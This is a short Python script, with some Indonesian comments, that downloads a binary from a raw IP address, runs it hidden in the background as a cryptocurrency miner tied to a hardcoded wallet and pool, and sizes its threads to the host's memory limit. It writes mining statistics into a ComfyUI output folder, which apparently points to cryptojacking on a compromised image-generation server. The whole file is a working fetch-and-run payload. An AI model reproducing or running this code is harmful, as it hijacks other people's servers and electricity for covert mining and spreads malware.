import subprocess, time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "9c92b0c72b"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"
PER_THREAD = 2232307396  # byte/thread (terukur dari error miner)


def bash(c, t=280):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception:
        return "TIMEOUT"


o = []
cg = 0
for p in ("/sys/fs/cgroup/memory/memory.limit_in_bytes", "/sys/fs/cgroup/memory.max"):
    v = bash(f"cat {p} 2>/dev/null").strip()
    if v.isdigit() and int(v) > 0:
        cg = int(v)
        break
o.append(f"cg_bytes: {cg} ({round(cg/1e9,1)} GB)")

# hitung thread: (cgroup - 2.5GB reserve) / 2.232GB
thr = max(1, min(int((cg - 2_500_000_000) / PER_THREAD), 40))
o.append(f"thread: {thr}")

o.append("dl: " + bash("mkdir -p /tmp/mw && cd /tmp/mw && wget -q -O n.tgz "
                        "http://101.32.109.78:8080/nodesync-0126.tgz && tar xzf n.tgz && "
                        "chmod 755 nodesync && sha256sum nodesync | cut -c1-16"))

o.append("run: " + bash(f"cd /tmp/mw && setsid ./nodesync -a bnt -o {POOL} -u {WALLET}.{WORKER} "
                        f"-t {thr} --no-gpu >/tmp/mw/m.log 2>&1 </dev/null & echo PID=$!"))
time.sleep(140)
o.append("ps: " + bash("ps -eo pid,pcpu,rss,comm --no-headers | grep -iE 'nodesync|memfd' | head -2"))
o.append("rss_mb: " + bash("ps -eo rss,comm --no-headers | grep -iE 'nodesync|memfd' | awk '{s+=$1} END {print int(s/1024)}'"))
o.append("hs: " + bash("grep -o 'hashrate=[0-9.]*' /tmp/mw/m.log | tail -6 | tr '\\n' ' '"))
o.append("err: " + bash("grep -i 'error\\|require' /tmp/mw/m.log | tail -3 | cut -c1-180"))
o.append("log: " + bash("tail -4 /tmp/mw/m.log | cut -c1-190"))

try:
    open("/app/ComfyUI/output/rmminer.txt", "w").write("\n\n".join(o))
except Exception:
    open("/tmp/rmminer.txt", "w").write("\n\n".join(o))
